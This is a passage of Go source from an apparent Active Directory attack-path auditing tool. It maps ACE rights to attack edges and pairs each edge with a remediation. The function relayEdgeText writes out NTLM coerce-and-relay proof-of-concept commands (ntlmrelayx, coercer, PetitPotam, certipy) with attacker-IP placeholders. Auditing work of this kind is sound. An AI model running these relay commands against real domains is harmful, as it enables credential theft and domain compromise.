		if !limited || slices.Contains(targets, targetKind) {
			return kind, rem
		}
		var bit uint32
		switch kind {
		case "ForceChangePassword", "AllExtendedRights", "ReadLAPSPassword", "GetChanges", "GetChangesAll":
			bit = 0x100
		default: // property writes
			bit = 0x20
		}
		if ace.AccessMask&bit == 0 {
			break
		}
		ace.AccessMask &^= bit
	}
	return "", ""
}

func classifyACERights(targetKind, targetName string, ace model.ACE) (kind, rem string) {
	otLower := strings.ToLower(ace.ObjectType)
	// 0xF01FF is the AD "full control" mask: how GenericAll appears once the generic bit is mapped.
	if ace.AccessMask&0x10000000 != 0 || ace.AccessMask&0xF01FF == 0xF01FF {
		return "GenericAll",
			"Remove non-Tier0 GenericAll ACE from " + targetName
	}
	if ace.AccessMask&0x40000 != 0 {
		return "WriteDacl",
			"Remove non-Tier0 WriteDacl ACE from " + targetName
	}
	if ace.AccessMask&0x80000 != 0 {
		return "WriteOwner",
			"Restore Tier-0 owner and remove WriteOwner ACE on " + targetName
	}
	if ace.AccessMask&0x40000000 != 0 || (ace.AccessMask&0x20 != 0 && ace.ObjectType == "" && targetKind != "template" && targetKind != "ca") {
		return "GenericWrite",
			"Remove GenericWrite ACE from " + targetName
	}
	if ace.AccessMask&0x100 != 0 {
		// One replication right alone does not allow DCSync: the post-processing pass turns a
		// principal holding both (directly or through groups) into a DCSync edge.
		if strings.Contains(otLower, "1131f6ad") {
			return "GetChangesAll",
				"Remove DS-Replication-Get-Changes-All ACE on domain root"
		}
		if strings.Contains(otLower, "1131f6aa") {
			return "GetChanges",
				"Remove DS-Replication-Get-Changes ACE on domain root"
		}
		if strings.Contains(otLower, "00299570") {
			return "ForceChangePassword",
				"Remove User-Force-Change-Password ACE"
		}
		if strings.Contains(otLower, "ms-mcs-admpwd") || strings.Contains(otLower, "mslaps-password") || strings.Contains(otLower, "mslaps-encryptedpassword") {
			return "ReadLAPSPassword",
				"Restrict LAPS password read rights on " + targetName + " to Tier-1/Tier-0 admins"
		}
		if (strings.Contains(otLower, "0e10c968") || strings.Contains(otLower, "a05b8cc2")) && targetKind != "ca" {
			return "Enroll", ""
		}
		if ace.ObjectType == "" && targetKind != "ca" && targetKind != "template" {
			return "AllExtendedRights",
				"Remove unfiltered AllExtendedRights ACE from " + targetName
		}
	}
	if ace.AccessMask&0x20 != 0 {
		switch {
		case strings.Contains(otLower, "bf9679c0"):
			return "AddMember",
				"Remove WriteProperty(member) ACE from " + targetName
		case strings.Contains(otLower, "5b47d60f"):
			return "AddKeyCredentialLink",
				"Remove WriteProperty(msDS-KeyCredentialLink) ACE"
		case strings.Contains(otLower, "00fbf30c"):
			return "WriteAltSecurityIdentities",
				"Remove WriteProperty(altSecurityIdentities) ACE from " + targetName
		case strings.Contains(otLower, "3f78c3e5"):
			return "WriteAccountRestrictions",
				"Remove WriteProperty(msDS-AllowedToActOnBehalfOfOtherIdentity) ACE from " + targetName
		case strings.Contains(otLower, "f3a64788"):
			return "WriteSPN",
				"Remove WriteProperty(servicePrincipalName) ACE"
		case targetKind == "template" && !strings.Contains(otLower, "0e10c968") && !strings.Contains(otLower, "a05b8cc2"):
			return "WriteProperty",
				"Remove WriteProperty ACE on certificate template " + targetName
		}
	}
	if targetKind == "group" && ace.AccessMask&0x8 != 0 && (ace.ObjectType == "" || strings.Contains(otLower, "bf9679c0")) {
		return "AddSelf",
			"Remove Self-Membership (ADS_RIGHT_DS_SELF) ACE from " + targetName
	}
	if targetKind == "ou" && ace.AccessMask&0x1 != 0 && (ace.ObjectType == "" || strings.Contains(otLower, "bf967a86") || strings.Contains(otLower, "bf967aba")) {
		return "CreateChild",
			"Remove non-Tier0 CreateChild ACE from OU " + targetName
	}
	return "", ""
}

func expandPropertySets(aces []model.ACE) []model.ACE {
	out := make([]model.ACE, 0, len(aces))
	for _, a := range aces {
		out = append(out, acl.ExpandPropertySet(a)...)
	}
	return out
}

// caIDsFor maps CA names to graph IDs; with no names it keeps the fallback list.
func caIDsFor(names, fallback []string) []string {
	if len(names) == 0 {
		return fallback
	}
	out := make([]string, 0, len(names))
	for _, n := range names {
		out = append(out, "CA:"+strings.ToUpper(n))
	}
	return out
}

func hasAuthEKU(ekus []string) bool {
	if len(ekus) == 0 {
		return true
	}
	for _, e := range ekus {
		switch e {
		case "1.3.6.1.5.5.7.3.2", "1.3.6.1.4.1.311.20.2.2", "1.3.6.1.5.2.3.4", "2.5.29.37.0":
			return true
		}
	}
	return false
}

func hasOID(list []string, oid string) bool {
	for _, s := range list {
		if s == oid {
			return true
		}
	}
	return false
}

// isPrivPrincipalSID reports whether sid is a Tier-0 principal of this domain. Domain-relative
// RIDs (Administrator 500, Domain Admins 512, Domain Controllers 516, Key Admins 526) only count
// under this domain's SID: the same RID in a trusted domain is an ordinary foreign principal whose
// rights here must stay visible. Forest-wide groups (Schema Admins 518, Enterprise Admins 519,
// Enterprise Key Admins 527) live in the forest root, whose SID is not collected, so they count
// under any domain SID.
func isPrivPrincipalSID(sid, domainSID string) bool {
	if sid == "" {
		return false
	}
	if strings.HasPrefix(sid, "S-1-5-21-") && domainSID != "" {
		idx := strings.LastIndex(sid, "-")
		prefix, rid := sid[:idx], sid[idx+1:]
		switch rid {
		case "518", "519", "527":
			return true
		case "500", "512", "516", "526":
			return strings.EqualFold(prefix, domainSID)
		}
		return false
	}
	if acl.IsPrivilegedSID(sid) {
		return true
	}
	// Account/Server/Backup/Print Operators: BUILTIN groups, so matched by suffix like
	// acl.IsPrivilegedSID's own universal SIDs - BloodHound CE namespaces a BUILTIN SID by domain
	// (e.g. "CORP.EXAMPLE.COM-S-1-5-32-548"), which an exact match would miss entirely.
	for _, rid := range []string{"S-1-5-32-548", "S-1-5-32-549", "S-1-5-32-550", "S-1-5-32-551"} {
		if sid == rid || strings.HasSuffix(sid, "-"+rid) {
			return true
		}
	}
	for _, rid := range []string{"-526", "-527"} {
		if strings.HasSuffix(sid, rid) {
			return true
		}
	}
	return false
}

// goAccountID, goComputerID and goGroupID give the node ID used for an object everywhere in
// the builder, so edges from SID-less objects land on the same node.
func goAccountID(a model.Account) string {
	if a.SID != "" {
		return a.SID
	}
	return "USER:" + strings.ToUpper(a.SAMAccountName)
}

func goComputerID(c model.Computer) string {
	if c.SID != "" {
		return c.SID
	}
	return "COMP:" + strings.ToUpper(c.Name)
}

func goGroupID(g model.Group) string {
	if g.SID != "" {
		return g.SID
	}
	return "GROUP:" + strings.ToUpper(g.SAMAccountName)
}

// goDCIDForDN returns the DC node ID for a computer object that is a DC.
func goDCIDForDN(dcs []model.DomainController, dn, fallback string) string {
	for _, dc := range dcs {
		if strings.EqualFold(dc.DN, dn) {
			if dc.SID != "" {
				return dc.SID
			}
			return "DC:" + strings.ToUpper(dc.Hostname)
		}
	}
	return fallback
}

// goSortedNodeIDs returns the node map's keys in sorted order for deterministic iteration.
func goSortedNodeIDs(m map[string]*Node) []string {
	ids := make([]string, 0, len(m))
	for id := range m {
		ids = append(ids, id)
	}
	sort.Strings(ids)
	return ids
}

// goSortedKeys returns a bool map's keys in sorted order.
func goSortedKeys(m map[string]bool) []string {
	out := make([]string, 0, len(m))
	for k := range m {
		out = append(out, k)
	}
	sort.Strings(out)
	return out
}

// goGenericControlKind names the object-wide control an ACE grants (GenericAll, GenericWrite or
// write-all-properties, WriteDacl, WriteOwner), or "" when it is narrower than that.
func goGenericControlKind(ace model.ACE) string {
	m := ace.AccessMask
	switch {
	case m&0x10000000 != 0 || m&0xF01FF == 0xF01FF:
		return "GenericAll"
	case m&0x40000 != 0:
		return "WriteDacl"
	case m&0x80000 != 0:
		return "WriteOwner"
	case m&0x40000000 != 0 || (m&0x20 != 0 && ace.ObjectType == ""):
		return "GenericWrite"
	}
	return ""
}

// goClassMatches reports whether an inheritable ACE scoped to class (InheritedObjectType, ""
// for all classes) applies to a node of the given kind.
func goClassMatches(class, kind string) bool {
	if class == "" {
		return true
	}
	c := strings.ToLower(class)
	switch kind {
	case "User":
		return c == "user" || c == "inetorgperson"
	case "GMSA":
		return c == "msds-groupmanagedserviceaccount" || c == "7b8b558a-93a5-4af7-adca-c017e67f1057"
	case "Computer":
		return c == "computer"
	case "Group":
		return c == "group"
	case "OU":
		return c == "organizationalunit"
	}
	return false
}

func goScopeLabel(class string) string {
	if class == "" {
		return "all descendant objects"
	}
	return "descendant " + class + " objects"
}

// goTrustPartnerName returns the partner's DNS name: trustPartner when collected, else the CN of
// the trusted-domain object's DN (which is named after the partner).
func goTrustPartnerName(tr model.Trust) string {
	if tr.TrustPartner != "" {
		return strings.TrimSuffix(tr.TrustPartner, ".")
	}
	if tr.PartnerDN == "" {
		return ""
	}
	if !strings.Contains(tr.PartnerDN, "=") {
		return tr.PartnerDN
	}
	return shortDNName(tr.PartnerDN)
}

// goEdgeNum parses the numeric part of an "e-N" edge ID for stable ordering.
func goEdgeNum(id string) int {
	n, err := strconv.Atoi(strings.TrimPrefix(id, "e-"))
	if err != nil {
		return 1 << 30
	}
	return n
}

// aceLabel renders "<rights> ACE (<objectType>) on <suffix>", dropping the
// parens when objectType is empty (plain rights like GenericAll carry no
// extended-right GUID, so there's nothing to put inside them).
func aceLabel(rights []string, objectType, suffix string) string {
	r := strings.Join(rights, "|")
	if objectType == "" {
		return fmt.Sprintf("%s ACE on %s", r, suffix)
	}
	return fmt.Sprintf("%s ACE (%s) on %s", r, objectType, suffix)
}

func qualifyName(sam, domainFQDN string) string {
	if sam == "" {
		return ""
	}
	if strings.Contains(sam, "@") || strings.Contains(sam, "\\") {
		return strings.ToUpper(sam)
	}
	return strings.ToUpper(sam + "@" + domainFQDN)
}

func dnFromFQDN(fqdn string) string {
	parts := strings.Split(strings.ToLower(fqdn), ".")
	var dcs []string
	for _, p := range parts {
		if p != "" {
			dcs = append(dcs, "DC="+p)
		}
	}
	return strings.Join(dcs, ",")
}

func shortDNName(dn string) string {
	first := strings.Split(dn, ",")[0]
	if idx := strings.Index(first, "="); idx >= 0 && idx+1 < len(first) {
		return first[idx+1:]
	}
	return dn
}

func parentDNOf(dn string) string {
	idx := strings.Index(dn, ",")
	if idx < 0 || idx+1 >= len(dn) {
		return ""
	}
	return strings.TrimSpace(dn[idx+1:])
}

// relayEdgeText gives the abuse command and the fix for a coerce-and-relay edge.
func relayEdgeText(p relay.Path) (poc shellCmd, rem string) {
	coerced := any(shellCmd("<coerced_host>"))
	if len(p.Coerced) > 0 {
		coerced = strings.ToLower(p.Coerced[0])
	}
	to := any(shellCmd("<relay_target>"))
	if len(p.RelayTo) > 0 {
		to = strings.ToLower(p.RelayTo[0])
	}
	switch p.Kind {
	case relay.KindSMB:
		return cmdf("impacket-ntlmrelayx -t smb://%s -smb2support -socks\ncoercer coerce -t %s -l <attacker_ip> -u '<user>' -p '<pass>'", strings.ToLower(p.TargetName), coerced),
			"Require SMB signing on " + p.TargetName + " and remove computer accounts from its local Administrators"
	case relay.KindLDAP, relay.KindLDAPS:
		scheme := "ldap"
		fix := "Enforce LDAP signing (LDAPServerIntegrity=2) on every DC"
		if p.Kind == relay.KindLDAPS {
			scheme = "ldaps"
			fix = "Require LDAPS channel binding (LdapEnforceChannelBinding=2) on every DC"
		}
		return cmdf("impacket-ntlmrelayx -t %s://%s --delegate-access\nPetitPotam.py -u '<user>' -p '<pass>' '<attacker_netbios>@80/x' %s", scheme, to, coerced),
			fix + ", and stop the WebClient service on " + p.TargetName + " if it is not needed"
	case relay.KindADCS:
		tmpl := "Machine"
		if p.TargetIsDC {
			tmpl = "DomainController"
		}
		return cmdf("impacket-ntlmrelayx -t http://<ca_host>/certsrv/certfnsh.asp -smb2support --adcs --template %s\nPetitPotam.py -u '<user>' -p '<pass>' <attacker_ip> %s", tmpl, coerced),
			"Disable NTLM on the CA web enrollment endpoints or require HTTPS with Extended Protection (EPA)"
	case relay.KindADCSRPC:
		return cmdf("certipy relay -target rpc://<ca_host> -ca '%s'\nPetitPotam.py -u '<user>' -p '<pass>' <attacker_ip> %s", p.RelayTo[0], coerced),
			"Enable IF_ENFORCEENCRYPTICERTREQUEST on the CA (certutil -setreg CA\\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST)"
	}
	return "", ""
}

// underOU reports whether dn sits inside an OU below root (its parent chain up to root holds an
// OU), so control of that OU already reaches it through Contains edges.
func underOU(dn, root string) bool {
	rel, ok := strings.CutSuffix(strings.ToLower(dn), ","+strings.ToLower(root))
	if !ok {
		return false
	}
	parts := strings.Split(rel, ",")
	for _, p := range parts[1:] {
		if strings.HasPrefix(strings.TrimSpace(p), "ou=") {
			return true
		}
	}
	return false
}
